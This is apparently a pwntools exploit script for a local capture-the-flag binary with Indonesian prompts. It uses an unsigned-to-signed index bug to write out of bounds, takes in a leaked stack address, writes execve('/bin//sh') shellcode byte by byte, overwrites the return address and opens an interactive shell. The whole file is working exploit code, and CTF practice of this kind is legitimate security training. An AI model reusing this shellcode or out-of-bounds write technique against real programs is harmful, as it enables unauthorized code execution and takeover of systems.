from pwn import *


binary_path = './chall' 
context.binary = binary_path
context.log_level = 'critical'
shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"

def get_idx(target_index): # Index calculator exploiting the unsigned to signed vuln
    val = (1 << 32) + target_index + 1
    return str(val).encode()

def attempt_exploit():
    try:
        p = process(binary_path, stdin=process.PTY, stdout=process.PTY)
        
        # Helper for synchronized sending cuz i had some weird errors
        def safe_send(delim, payload):
            p.recvuntil(delim, timeout=0.5)
            p.sendline(payload)

        safe_send(b"namamu: ", b"A")

        safe_send(b">> ", get_idx(-15))
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", b"11")
        safe_send(b"Miss: ", b"173")


        safe_send(b">> ", get_idx(-14))
        safe_send(b"Perfect: ", b"171") 
        safe_send(b"Great: ", b"190")
        safe_send(b"Good: ", b"238")
        safe_send(b"Miss: ", b"11")


        safe_send(b">> ", get_idx(-13))
        safe_send(b"Perfect: ", b"173")
        safe_send(b"Great: ", b"171")
        safe_send(b"Good: ", b"0")
        safe_send(b"Miss: ", b"0")

  
        safe_send(b">> ", b"1")
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", b"0")
        safe_send(b"Miss: ", b"0")


        p.recvuntil(b"hadiah kecil untuk kamu: ")
        leak_str = p.recvline().strip()
        v6_addr = int(leak_str, 16)
        
        shellcode_addr = v6_addr + 8
        addr_bytes = p64(shellcode_addr)
        
        print(f"[+] Leak: {hex(v6_addr)}")
        print(f"[+] Target SC: {hex(shellcode_addr)}")


        safe_send(b">> ", get_idx(-23))
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", b"100")    # Set attempt limit to 100
        safe_send(b"Miss: ", b"0")

        #Shellcode write

        safe_send(b">> ", get_idx(-13))
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", str(shellcode[0]).encode()) 
        safe_send(b"Miss: ", str(shellcode[1]).encode()) 

        safe_send(b">> ", get_idx(-12))
        safe_send(b"Perfect: ", str(shellcode[2]).encode())
        safe_send(b"Great: ",   str(shellcode[3]).encode())
        safe_send(b"Good: ",    str(shellcode[4]).encode())
        safe_send(b"Miss: ",    str(shellcode[5]).encode())

        safe_send(b">> ", get_idx(-11))
        safe_send(b"Perfect: ", str(shellcode[6]).encode())
        safe_send(b"Great: ",   str(shellcode[7]).encode())
        safe_send(b"Good: ",    str(shellcode[8]).encode())
        safe_send(b"Miss: ",    str(shellcode[9]).encode())

        safe_send(b">> ", get_idx(-10))
        safe_send(b"Perfect: ", str(shellcode[10]).encode())
        safe_send(b"Great: ",   str(shellcode[11]).encode())
        safe_send(b"Good: ",    str(shellcode[12]).encode())
        safe_send(b"Miss: ",    str(shellcode[13]).encode())

        safe_send(b">> ", get_idx(-9))
        safe_send(b"Perfect: ", str(shellcode[14]).encode())
        safe_send(b"Great: ",   str(shellcode[15]).encode())
        safe_send(b"Good: ",    str(shellcode[16]).encode())
        safe_send(b"Miss: ",    str(shellcode[17]).encode())

        safe_send(b">> ", get_idx(-8))
        safe_send(b"Perfect: ", str(shellcode[18]).encode())
        safe_send(b"Great: ",   str(shellcode[19]).encode())
        safe_send(b"Good: ",    str(shellcode[20]).encode())
        safe_send(b"Miss: ",    str(shellcode[21]).encode())
        
        safe_send(b">> ", get_idx(-7))
        safe_send(b"Perfect: ", str(shellcode[22]).encode())
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", b"0")
        safe_send(b"Miss: ", b"0")

        # Overwrite Return Address to shellcode location
        # Target: Offset -66

        safe_send(b">> ", get_idx(-17))
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", str(addr_bytes[0]).encode())
        safe_send(b"Miss: ", str(addr_bytes[1]).encode())

        safe_send(b">> ", get_idx(-16))
        safe_send(b"Perfect: ", str(addr_bytes[2]).encode())
        safe_send(b"Great: ",   str(addr_bytes[3]).encode())
        safe_send(b"Good: ",    str(addr_bytes[4]).encode())
        safe_send(b"Miss: ",    str(addr_bytes[5]).encode())

        safe_send(b">> ", get_idx(-15))
        safe_send(b"Perfect: ", str(addr_bytes[6]).encode())
        safe_send(b"Great: ",   str(addr_bytes[7]).encode())
        safe_send(b"Good: ", b"0")
        safe_send(b"Miss: ", b"0")

        safe_send(b">> ", get_idx(-20))
        safe_send(b"Perfect: ", b"0")
        safe_send(b"Great: ", b"0")
        safe_send(b"Good: ", b"200")    # Set current attempt count to >100
        safe_send(b"Miss: ", b"0")

        p.interactive()

    except Exception as e:
        print(f"[-] Error: {e}")
        try: p.close()
        except: pass

attempt_exploit()